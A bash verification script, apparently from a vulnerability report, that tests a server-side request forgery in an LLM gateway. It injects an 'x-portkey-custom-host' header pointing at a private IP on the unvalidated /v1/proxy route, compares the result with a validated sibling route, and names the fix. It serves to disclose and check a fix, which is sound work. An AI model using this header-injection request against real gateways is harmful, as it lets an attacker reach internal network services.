#!/usr/bin/env bash
# PTK-SSRF-01 — Automated differential verification script.
#
# Runs the SSRF proof against a live gateway and a private-network listener,
# then reports PASS/FAIL with an exit code suitable for CI.
#
# Exit codes:
#   0  = VULNERABLE (proof confirmed: proxy route reaches internal host,
#                       validated route blocks it)
#   1  = NOT VULNERABLE (fix applied: both routes block private host)
#   2  = PREFLIGHT FAILURE (gateway not reachable, listener not reachable,
#                           missing dependencies, etc.)
#
# Usage:
#   GATEWAY=http://127.0.0.1:8787 \
#   INTERNAL_IP=172.17.0.1 \
#   PORT=9009 \
#   ./scripts/verify_ssrf.sh
set -euo pipefail

###############################################################################
# Configuration
###############################################################################
GATEWAY="${GATEWAY:-http://127.0.0.1:8787}"
INTERNAL_IP="${INTERNAL_IP:-172.17.0.1}"
PORT="${PORT:-9009}"
HIT="/tmp/ptk-ssrf-verify-hit.json"
PAYLOAD='{"model":"gpt-4o","messages":[{"role":"user","content":"PTK-SSRF-VERIFY"}]}'

VULN_ROUTE="${GATEWAY}/v1/proxy/openai/chat/completions"
CTRL_ROUTE="${GATEWAY}/v1/chat/completions"
CUSTOM_HOST="http://${INTERNAL_IP}:${PORT}"

###############################################################################
# Helpers
###############################################################################
log()  { printf '[verify] %s\n' "$*"; }
err()  { printf '[verify][ERROR] %s\n' "$*" >&2; }

check_dependency() {
  if ! command -v "$1" >/dev/null 2>&1; then
    err "missing dependency: $1"
    exit 2
  fi
}

http_code() {
  curl -s -m 15 -o /dev/null -w '%{http_code}' "$@"
}

http_body() {
  curl -s -m 15 "$@"
}

###############################################################################
# Pre-flight checks
###############################################################################
log "Pre-flight checks"
check_dependency curl
check_dependency python3

# Gateway reachable?
GW_CODE=$(http_code --connect-timeout 5 "${GATEWAY}/" 2>/dev/null || echo "000")
if [ "$GW_CODE" = "000" ]; then
  err "gateway not reachable at ${GATEWAY}"
  err "  start with: npx tsx src/start-server.ts --port=8787 --headless"
  exit 2
fi
log "gateway reachable at ${GATEWAY} (HTTP ${GW_CODE})"

# Listener reachable on private address?
LISTENER_CODE=$(http_code --connect-timeout 5 "http://${INTERNAL_IP}:${PORT}/" 2>/dev/null || echo "000")
if [ "$LISTENER_CODE" = "000" ]; then
  err "listener not reachable at http://${INTERNAL_IP}:${PORT}/"
  err "  start: python3 pocs/internal_listener.py ${INTERNAL_IP} ${PORT} ${HIT}"
  exit 2
fi
log "listener reachable at http://${INTERNAL_IP}:${PORT}/ (HTTP ${LISTENER_CODE})"

rm -f "$HIT"

###############################################################################
# Test 1: Vulnerable route — should reach internal host (SSRF confirmed)
###############################################################################
log "Test 1: vulnerable route POST /v1/proxy/* (no requestValidator)"
VULN_CODE=$(http_code -w '%{http_code}' -X POST "$VULN_ROUTE" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: ${CUSTOM_HOST}" \
  -d "$PAYLOAD" -o /dev/null 2>/dev/null)
VULN_BODY=$(http_body -X POST "$VULN_ROUTE" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: ${CUSTOM_HOST}" \
  -d "$PAYLOAD" 2>/dev/null)

log "  vulnerable route HTTP: ${VULN_CODE}"
log "  vulnerable route body: ${VULN_BODY}"

if [ "$VULN_CODE" = "200" ]; then
  log "  RESULT: vulnerable route returned HTTP 200 — SSRF CONFIRMED"
else
  log "  RESULT: vulnerable route returned HTTP ${VULN_CODE} — SSRF NOT CONFIRMED"
fi

# Did the listener record the request?
if [ -f "$HIT" ]; then
  LOGGED_METHOD=$(python3 -c "import json;print(json.load(open('$HIT'))['method'])" 2>/dev/null || echo "unknown")
  LOGGED_HOST=$(python3 -c "import json;print(json.load(open('$HIT'))['headers'].get('host',''))" 2>/dev/null || echo "unknown")
  log "  listener recorded: method=${LOGGED_METHOD} host=${LOGGED_HOST}"
else
  log "  listener recorded nothing (no hit file)"
fi

###############################################################################
# Test 2: Control route — should be blocked by requestValidator
###############################################################################
log "Test 2: control route POST /v1/* (with requestValidator)"
CTRL_CODE=$(http_code -w '%{http_code}' -X POST "$CTRL_ROUTE" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: ${CUSTOM_HOST}" \
  -d "$PAYLOAD" -o /dev/null 2>/dev/null)
CTRL_BODY=$(http_body -X POST "$CTRL_ROUTE" \
  -H 'content-type: application/json' \
  -H 'x-portkey-provider: openai' \
  -H "x-portkey-custom-host: ${CUSTOM_HOST}" \
  -d "$PAYLOAD" 2>/dev/null)

log "  control route HTTP: ${CTRL_CODE}"
log "  control route body: ${CTRL_BODY}"

if [ "$CTRL_CODE" = "400" ] && echo "$CTRL_BODY" | grep -qi "Invalid custom host"; then
  log "  RESULT: control route returned HTTP 400 'Invalid custom host' — VALIDATOR WORKING"
else
  log "  RESULT: control route returned HTTP ${CTRL_CODE} — VALIDATOR NOT BLOCKING (unexpected)"
fi

# Listener should NOT have received a second request
SECOND_HIT=0
if [ -f "$HIT" ]; then
  PREV_SIZE=$(stat -c%s "$HIT" 2>/dev/null || echo 0)
  CTRL_CODE2=$(http_code -w '%{http_code}' -X POST "$CTRL_ROUTE" \
    -H 'content-type: application/json' \
    -H 'x-portkey-provider: openai' \
    -H "x-portkey-custom-host: ${CUSTOM_HOST}" \
    -d "$PAYLOAD" -o /dev/null 2>/dev/null)
  POST_SIZE=$(stat -c%s "$HIT" 2>/dev/null || echo 0)
  if [ "$PREV_SIZE" = "$POST_SIZE" ]; then
    log "  listener received no additional requests (control route blocked)"
  else
    log "  WARNING: listener received additional requests — validator may be bypassed"
    SECOND_HIT=1
  fi
fi

###############################################################################
# Verdict
###############################################################################
echo ""
echo "============================================"
echo "PTK-SSRF-01 VERDICT"
echo "============================================"

if [ "$VULN_CODE" = "200" ] && [ "$CTRL_CODE" = "400" ] && [ "$SECOND_HIT" = "0" ]; then
  echo "STATUS: VULNERABLE (proof confirmed)"
  echo "  - /v1/proxy/* reaches internal host (HTTP 200) — SSRF confirmed"
  echo "  - /v1/* blocks private host (HTTP 400) — validator working on sibling route"
  echo "  - Fix: add requestValidator to /v1/proxy/*"
  exit 0
elif [ "$VULN_CODE" = "400" ] && [ "$CTRL_CODE" = "400" ]; then
  echo "STATUS: NOT VULNERABLE (fix appears applied)"
  echo "  - Both routes block private host (HTTP 400)"
  echo "  - /v1/proxy/* now has requestValidator"
  exit 1
else
  echo "STATUS: INCONCLUSIVE"
  echo "  - vulnerable route: HTTP ${VULN_CODE}"
  echo "  - control route:    HTTP ${CTRL_CODE}"
  exit 2
fi